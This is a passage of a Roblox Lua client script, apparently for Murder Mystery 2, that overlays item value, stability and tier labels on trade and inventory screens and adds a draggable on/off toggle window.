	if isOffer then local found = false; for _, l in ipairs(_cLabels) do if l == lbl then found = true break end end; if not found then table.insert(_cLabels, lbl) end end

	local sl = parent:FindFirstChild("StabilityLabel")
	if stab and stab ~= "N/A" and stab ~= "" then
		local sc = Color3.fromRGB(255, 255, 255)
		if sl and sl:IsA("TextLabel") then if sl.Text ~= stab then sl.Text = stab end; sl.TextColor3 = sc; sl.Position = UDim2.new(0, 4, 0, 18); sl.ZIndex = 150
		else
			if sl then pcall(function() sl:Destroy() end) end
			sl = Instance.new("TextLabel"); sl.Name = "StabilityLabel"; sl.Size = UDim2.new(0.65, 0, 0, 10); sl.Position = UDim2.new(0, 4, 0, 18); sl.TextXAlignment = Enum.TextXAlignment.Left; sl.BackgroundTransparency = 1; sl.Text = stab; sl.TextColor3 = sc; sl.TextScaled = true; sl.Font = Enum.Font.SourceSansBold; sl.ZIndex = 150; sl.TextStrokeTransparency = 0.5; sl.TextStrokeColor3 = Color3.fromRGB(0, 0, 0); sl.Parent = parent
		end
		if isOffer then local found = false; for _, l in ipairs(_cLabels) do if l == sl then found = true break end end; if not found then table.insert(_cLabels, sl) end end
	else if sl then pcall(function() sl:Destroy() end) end end

	local tl = parent:FindFirstChild("TierLabel")
	if tier and tier ~= "N/A" and tier ~= "" then
		local tt = tostring(tier); local tc = Color3.fromRGB(255, 255, 255)
		if tl and tl:IsA("TextLabel") then if tl.Text ~= tt then tl.Text = tt end; tl.TextColor3 = tc; tl.Position = UDim2.new(0, 4, 0, 28); tl.ZIndex = 150
		else
			if tl then pcall(function() tl:Destroy() end) end
			tl = Instance.new("TextLabel"); tl.Name = "TierLabel"; tl.Size = UDim2.new(0.65, 0, 0, 10); tl.Position = UDim2.new(0, 4, 0, 28); tl.TextXAlignment = Enum.TextXAlignment.Left; tl.BackgroundTransparency = 1; tl.Text = tt; tl.TextColor3 = tc; tl.TextScaled = true; tl.Font = Enum.Font.SourceSansBold; tl.ZIndex = 150; tl.TextStrokeTransparency = 0.5; tl.TextStrokeColor3 = Color3.fromRGB(0, 0, 0); tl.Parent = parent
		end
		if isOffer then local found = false; for _, l in ipairs(_cLabels) do if l == tl then found = true break end end; if not found then table.insert(_cLabels, tl) end end
	else if tl then pcall(function() tl:Destroy() end) end end
end

local function _cValLbls() for _, l in pairs(_cLabels) do pcall(function() l:Destroy() end) end; _cLabels = {} end

local function _procDesc(parent, isOffer)
	if not _en or not parent then return end
	for _, c in pairs(parent:GetDescendants()) do
		if c:IsA("GuiObject") then
			local cc = c:FindFirstChild("Container") or c
			if cc and (cc:FindFirstChild("Icon") or cc:FindFirstChild("ItemIcon")) then
				local nF = c:FindFirstChild("ItemName") or cc:FindFirstChild("ItemName")
				local lbl = nF and (nF:IsA("TextLabel") and nF or nF:FindFirstChild("Label") or nF:FindFirstChildWhichIsA("TextLabel"))
				if not lbl then lbl = c:FindFirstChild("ItemName", true) or c:FindFirstChild("Label", true) end
				if lbl and lbl:IsA("TextLabel") and lbl.Text ~= "" and lbl.Text ~= "Loading..." then _addLbl(cc, lbl.Text, c, isOffer) end
			end
		end
	end
end

local function _rmAll()
	for _, l in pairs(_cLabels) do pcall(function() l:Destroy() end) end
	_cLabels = {}
	local function scan(inst) if not inst then return end; for _, d in pairs(inst:GetDescendants()) do if d.Name == "ValueLabel" or d.Name == "StabilityLabel" or d.Name == "TierLabel" then pcall(function() d:Destroy() end) end end end
	local pg = _l:FindFirstChild("PlayerGui")
	if pg then scan(pg:FindFirstChild("TradeGUI")); scan(pg:FindFirstChild("TradeGUI_Phone")); scan(pg:FindFirstChild("MainGUI")); scan(pg:FindFirstChild("InventoryPhone")); scan(pg:FindFirstChild("Inventory_Phone")) end
	local rep = _r:FindFirstChild("ReplicatedStorage") or _r; if rep then scan(rep:FindFirstChild("MainGUI")) end
	if _tState.yourTitle and _tState.yourTitle:IsA("TextLabel") then local base = _tState.yourBase or _stripB(_tState.yourTitle.Text); if base == "" then base = "YOUR OFFER" end; if _tState.yourTitle.Text ~= base then _tState.yourTitle.Text = base end end
	_tState.yourBase = nil; _tState.yourTitle = nil
end

local function _sumOff(offer)
	local total = 0; if not offer then return total end
	local c = offer:FindFirstChild("Container", true) or offer
	for _, slot in pairs(c:GetChildren()) do
		if slot:IsA("GuiObject") and slot.Visible then
			local icon = slot:FindFirstChild("Icon", true) or slot:FindFirstChild("ItemIcon", true)
			if icon and icon:IsA("ImageLabel") and icon.Visible and icon.Image ~= "" then
				local nF = slot:FindFirstChild("ItemName", true) or slot:FindFirstChild("Name", true) or slot
				local lbl = nF:FindFirstChild("Label", true) or slot:FindFirstChild("Label", true) or slot:FindFirstChildWhichIsA("TextLabel", true)
				if lbl and lbl:IsA("TextLabel") and lbl.Visible and lbl.Text ~= "" and lbl.Text ~= "Loading..." then local _, val = _lookup(lbl.Text, slot); total = total + (val or 0) * _sC(slot, lbl.Text) end
			end
		end
	end
	return total
end

_stripB = function(text) if not text then return "" end return (text:gsub("%s*%[[%+%-]?[%d%.,]+[KkMm]?%]%s*$", "")) end

local function _getTGui() local pg = _l:FindFirstChild("PlayerGui"); if pg then local t = pg:FindFirstChild("TradeGUI") or pg:FindFirstChild("TradeGUI_Phone"); if t then return t end end; return _s:FindFirstChild("TradeGUI") or _s:FindFirstChild("TradeGUI_Phone") end
local function _isTA(tg) if not tg or not tg.Enabled then return false end; local c = tg:FindFirstChild("Container"); if not c or not c.Visible then return false end; local t = c:FindFirstChild("Trade"); if not t or not t.Visible then return false end; return true end
local function _isTPA(tgp)
	if not tgp or not tgp.Enabled then return false end
	local c = tgp:FindFirstChild("Container"); local t = c and c:FindFirstChild("Trade")
	if t and c.Visible and t.Visible then return true end
	local ina = tgp:FindFirstChild("Inactive"); local f = ina and ina:FindFirstChild("Frame"); local m = f and f:FindFirstChild("Main"); local t2 = m and m:FindFirstChild("Trade")
	if t2 and f.Visible and m.Visible and t2.Visible then return true end
	return false
end
local function _getT(tg)
	local c = tg and tg:FindFirstChild("Container"); local t = c and c:FindFirstChild("Trade"); if not t then return nil, nil, nil end
	local yo = t:FindFirstChild("YourOffer"); local to = t:FindFirstChild("TheirOffer")
	local yt = yo and (yo:FindFirstChild("Title") or yo:FindFirstChild("Title", true))
	return yt, yo, to
end
local function _fmtD(d)
	if d > 0 then return "  [+" .. _fmt(d) .. "]" end
	if d < 0 then return "  [" .. _fmt(d) .. "]" end
	return "  [0]"
end

local function _updT(t, tg)
	if not _en or not tg then return end
	local yt, yo, to = _getT(tg); if not yt or not yt:IsA("TextLabel") then return end
	if yt ~= _tState.yourTitle then _tState.yourTitle = yt; _tState.yourBase = nil end
	local base = _tState.yourBase; if not base then base = _stripB(yt.Text); if base == "" then base = "YOUR OFFER" end; _tState.yourBase = base end
	local y = _sumOff(yo or (t and t:FindFirstChild("YourOffer"))); local th = _sumOff(to or (t and t:FindFirstChild("TheirOffer")))
	if y == 0 and th == 0 then if yt.Text ~= base then yt.Text = base end
	else local nt = base .. _fmtD(th - y); if yt.Text ~= nt then yt.Text = nt end end
end

local function _resT()
	local d = _l:FindFirstChild("PlayerGui") and _l.PlayerGui:FindFirstChild("TradeGUI")
	local p = _l:FindFirstChild("PlayerGui") and _l.PlayerGui:FindFirstChild("TradeGUI_Phone")
	if not _isTA(d) and not _isTPA(p) then
		if _tState.yourTitle and _tState.yourTitle:IsA("TextLabel") then local base = _tState.yourBase or _stripB(_tState.yourTitle.Text); if base == "" then base = "YOUR OFFER" end; if _tState.yourTitle.Text ~= base then _tState.yourTitle.Text = base end end
		_tState.yourBase = nil; _tState.yourTitle = nil; _cValLbls()
	end
end

task.spawn(function()
	while _a and task.wait(0.35) do
		if _en then
			pcall(_resT)
			pcall(function()
				local pg = _l:FindFirstChild("PlayerGui"); local tg = pg and pg:FindFirstChild("TradeGUI")
				if _isTA(tg) then
					local c = tg:FindFirstChild("Container"); local t = c:FindFirstChild("Trade")
					if t then local yo = t:FindFirstChild("YourOffer"); if yo then _procDesc(yo, true) end; local to = t:FindFirstChild("TheirOffer"); if to then _procDesc(to, true) end; _updT(t, tg) end
					local i = c:FindFirstChild("Items"); if i and i.Visible then _procDesc(i, false) end; local i2 = c:FindFirstChild("Items2"); if i2 and i2.Visible then _procDesc(i2, false) end
				end
			end)
			pcall(function()
				local pg = _l:FindFirstChild("PlayerGui"); local tgp = pg and pg:FindFirstChild("TradeGUI_Phone")
				if _isTPA(tgp) then
					local c = tgp:FindFirstChild("Container")
					if c and c.Visible then local t = c:FindFirstChild("Trade"); if t and t.Visible then local yo = t:FindFirstChild("YourOffer"); if yo then _procDesc(yo, true) end; local to = t:FindFirstChild("TheirOffer"); if to then _procDesc(to, true) end; _updT(t, tgp) end; local i = c:FindFirstChild("Items"); if i and i.Visible then _procDesc(i, false) end; local i2 = c:FindFirstChild("Items2"); if i2 and i2.Visible then _procDesc(i2, false) end end
					local ina = tgp:FindFirstChild("Inactive"); local f = ina and ina:FindFirstChild("Frame"); local m = f and f:FindFirstChild("Main")
					if m and f.Visible and m.Visible then local t = m:FindFirstChild("Trade"); if t and t.Visible then local yo = t:FindFirstChild("YourOffer"); if yo then _procDesc(yo, true) end; local to = t:FindFirstChild("TheirOffer"); if to then _procDesc(to, true) end; _updT(t, tgp) end; local i = m:FindFirstChild("Items"); if i and i.Visible then _procDesc(i, false) end; local i2 = m:FindFirstChild("Items2"); if i2 and i2.Visible then _procDesc(i2, false) end end
				end
			end)
			pcall(function()
				local pg = _l:FindFirstChild("PlayerGui"); local rep = _r:FindFirstChild("ReplicatedStorage") or _r; local repM = rep:FindFirstChild("MainGUI"); local targets = {}
				if pg then local mg = pg:FindFirstChild("MainGUI"); local gf = mg and mg:FindFirstChild("Game"); if gf then table.insert(targets, gf) end; local l = mg and mg:FindFirstChild("Lobby"); if l then _procDesc(l, false) end end
				if repM then local gf = repM:FindFirstChild("Game"); if gf then table.insert(targets, gf) end; local l = repM:FindFirstChild("Lobby"); if l then _procDesc(l, false) end end
				for _, gf in ipairs(targets) do local inv = gf:FindFirstChild("Inventory"); if inv and (inv.Visible or gf.Parent == repM) then _procDesc(inv, false) end; local inv2 = gf:FindFirstChild("Inventory2"); if inv2 and (inv2.Visible or gf.Parent == repM) then _procDesc(inv2, false) end; local vp = gf:FindFirstChild("ViewProfile"); if vp and (vp.Visible or gf.Parent == repM) then _procDesc(vp, false) end; local cr = gf:FindFirstChild("Crafting"); if cr and (cr.Visible or gf.Parent == repM) then _procDesc(cr, false) end; local lb = gf:FindFirstChild("Leaderboard"); local insp = lb and lb:FindFirstChild("Inspect"); if insp and (insp.Visible or gf.Parent == repM) then _procDesc(insp, false) end end
				local pi = pg and (pg:FindFirstChild("InventoryPhone") or pg:FindFirstChild("Inventory_Phone")); if pi and pi.Visible then _procDesc(pi, false) end
			end)
		end
	end
end)

local function _setE(state)
	local ns; if state == nil then ns = not _en else ns = (state == true) end
	if _en == ns then return _en end
	_en = ns
	if not _en then pcall(_rmAll)
	else
		task.spawn(function()
			pcall(function()
				local pg = _l:FindFirstChild("PlayerGui")
				if pg then
					local mg = pg:FindFirstChild("MainGUI"); local gf = mg and mg:FindFirstChild("Game"); local inv = gf and gf:FindFirstChild("Inventory"); if inv and inv.Visible then _procDesc(inv, false) end
					local tg = pg:FindFirstChild("TradeGUI"); if _isTA(tg) then local c = tg:FindFirstChild("Container"); local t = c and c:FindFirstChild("Trade"); if t then local yo = t:FindFirstChild("YourOffer"); if yo then _procDesc(yo, true) end; local to = t:FindFirstChild("TheirOffer"); if to then _procDesc(to, true) end; _updT(t, tg) end end
				end
			end)
		end)
	end
	return _en
end

local function _togE() return _setE(not _en) end
local function _isEn() return _en end
local function _des() _a = false; _en = false; pcall(_rmAll); if _G._v_c then _G._v_c = nil end end

_G._v_c = function() _des() end

local _mm = {}
function _mm.SetEnabled(s, m) local st = (m ~= nil) and m or s; if s == _mm and m == nil then st = nil end; return _setE(st) end
function _mm.Toggle(self) return _togE() end
function _mm.IsEnabled(self) return _isEn() end
function _mm.Clear(self) pcall(_rmAll) end
function _mm.Destroy(self) _des() end

_G._mm = _mm
_G._setE = _setE
_G._togE = _togE
_G._isEn = _isEn

if type(getgenv) == "function" then local g = getgenv(); if type(g) == "table" then g._mm = _mm; g._setE = _setE; g._togE = _togE; g._isEn = _isEn end end

do
	local tw = game:GetService("TweenService"); local ui = game:GetService("UserInputService"); local cg = game:GetService("CoreGui")
	local gN = "MM2TradeValuesScreenGui"; local ac = Color3.fromRGB(40, 215, 168); local oc = Color3.fromRGB(54, 58, 72)
	pcall(function() local o = cg:FindFirstChild(gN); if o then o:Destroy() end end)
	pcall(function() local p = _l:FindFirstChild("PlayerGui"); local o = p and p:FindFirstChild(gN); if o then o:Destroy() end end)
	local mc, ma = {}, true
	local function tr(c) table.insert(mc, c); return c end
	local function aC(inst, r) local c = Instance.new("UICorner"); c.CornerRadius = UDim.new(0, r); c.Parent = inst end
	local function aS(inst, c, t, th) local s = Instance.new("UIStroke"); s.Color = c; s.Transparency = t; s.Thickness = th or 1; s.ApplyStrokeMode = Enum.ApplyStrokeMode.Border; s.Parent = inst end
	local sg = Instance.new("ScreenGui"); sg.Name = gN; sg.ResetOnSpawn = false; sg.DisplayOrder = 9999; sg.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
	local okC = pcall(function() sg.Parent = cg end); if not okC or sg.Parent == nil then sg.Parent = _l:WaitForChild("PlayerGui") end
	local wo = true
	local win = Instance.new("Frame"); win.Name = "ToggleOnlyWindow"; win.AnchorPoint = Vector2.new(1, 0); win.Position = UDim2.new(1, -14, 0, 10); win.Size = UDim2.fromOffset(236, 78); win.BackgroundColor3 = Color3.fromRGB(16, 18, 22); win.BorderSizePixel = 0; win.ZIndex = 150; win.Parent = sg; aC(win, 12); aS(win, Color3.fromRGB(255, 255, 255), 0.9, 1)
	local top = Instance.new("Frame"); top.Size = UDim2.new(1, 0, 0, 24); top.BackgroundColor3 = Color3.fromRGB(22, 25, 31); top.BorderSizePixel = 0; top.ZIndex = 151; top.Active = true; top.Parent = win; aC(top, 12)
	local dot = Instance.new("Frame"); dot.Size = UDim2.fromOffset(7, 7); dot.Position = UDim2.new(0, 9, 0.5, -3.5); dot.BackgroundColor3 = ac; dot.BorderSizePixel = 0; dot.ZIndex = 152; dot.Parent = top; aC(dot, 999)
	local title = Instance.new("TextLabel"); title.BackgroundTransparency = 1; title.Position = UDim2.new(0, 22, 0, 0); title.Size = UDim2.new(1, -30, 1, 0); title.Font = Enum.Font.GothamBold; title.TextSize = 11; title.TextXAlignment = Enum.TextXAlignment.Left; title.TextColor3 = Color3.fromRGB(244, 245, 249); title.Text = "TRADE VALUES"; title.ZIndex = 152; title.Parent = top
	do
		local dr, ds, sp = false, Vector2.zero, UDim2.new()
		tr(top.InputBegan:Connect(function(inp) if inp.UserInputType == Enum.UserInputType.MouseButton1 or inp.UserInputType == Enum.UserInputType.Touch then dr = true; ds = Vector2.new(inp.Position.X, inp.Position.Y); sp = win.Position end end))
		tr(ui.InputChanged:Connect(function(inp) if not dr then return end; if inp.UserInputType == Enum.UserInputType.MouseMovement or inp.UserInputType == Enum.UserInputType.Touch then local d = Vector2.new(inp.Position.X, inp.Position.Y) - ds; win.Position = UDim2.new(sp.X.Scale, sp.X.Offset + d.X, sp.Y.Scale, sp.Y.Offset + d.Y) end end))
		tr(ui.InputEnded:Connect(function(inp) if inp.UserInputType == Enum.UserInputType.MouseButton1 or inp.UserInputType == Enum.UserInputType.Touch then dr = false end end))
	end
	local tb = Instance.new("TextButton"); tb.Position = UDim2.new(0, 8, 0, 30); tb.Size = UDim2.new(1, -16, 0, 40); tb.BackgroundColor3 = Color3.fromRGB(25, 28, 36); tb.AutoButtonColor = false; tb.Active = true; tb.Text = ""; tb.ZIndex = 151; tb.Parent = win; aC(tb, 10); aS(tb, Color3.fromRGB(255, 255, 255), 0.9, 1)
	local tl = Instance.new("TextLabel"); tl.BackgroundTransparency = 1; tl.Position = UDim2.new(0, 10, 0, 0); tl.Size = UDim2.new(1, -68, 1, 0); tl.Font = Enum.Font.GothamBold; tl.TextSize = 12; tl.TextXAlignment = Enum.TextXAlignment.Left; tl.TextColor3 = Color3.fromRGB(244, 245, 249); tl.Text = "Trade Values"; tl.ZIndex = 152; tl.Parent = tb
	local pill = Instance.new("Frame"); pill.AnchorPoint = Vector2.new(1, 0.5); pill.Position = UDim2.new(1, -10, 0.5, 0); pill.Size = UDim2.fromOffset(44, 24); pill.BackgroundColor3 = ac; pill.BorderSizePixel = 0; pill.ZIndex = 152; pill.Parent = tb; aC(pill, 999)
	local knob = Instance.new("Frame"); knob.Size = UDim2.fromOffset(18, 18); knob.Position = UDim2.fromOffset(23, 3); knob.BackgroundColor3 = Color3.fromRGB(255, 255, 255); knob.BorderSizePixel = 0; knob.ZIndex = 153; knob.Parent = pill; aC(knob, 999)
	local ss = nil
	local function rP()
		local s = _en; if ss == s then return end; ss = s
		tw:Create(pill, TweenInfo.new(0.15), { BackgroundColor3 = s and ac or oc }):Play()
		tw:Create(knob, TweenInfo.new(0.16), { Position = s and UDim2.fromOffset(23, 3) or UDim2.fromOffset(3, 3) }):Play()
	end
	local lc = 0
	tr(tb.InputBegan:Connect(function(inp) if inp.UserInputType == Enum.UserInputType.MouseButton1 or inp.UserInputType == Enum.UserInputType.Touch then if os.clock() - lc < 0.2 then return end; lc = os.clock(); local ok, err = pcall(_setE, not _en); if not ok then warn(tostring(err)) end; rP() end end))
	tr(ui.InputBegan:Connect(function(inp, proc) if proc then return end; if inp.KeyCode == Enum.KeyCode.RightShift then wo = not wo; win.Visible = wo end end))
	task.spawn(function() while ma and sg.Parent do rP(); task.wait(0.4) end end)
	local function dm() ma = false; for _, c in ipairs(mc) do pcall(function() c:Disconnect() end) end; table.clear(mc); pcall(function() sg:Destroy() end) end
	_G._v_c = function() dm(); _des() end
	function _mm.Destroy(self) dm(); _des() end
	if type(getgenv) == "function" then local g = getgenv(); if type(g) == "table" then g._mm = _mm end end
end

return _mm
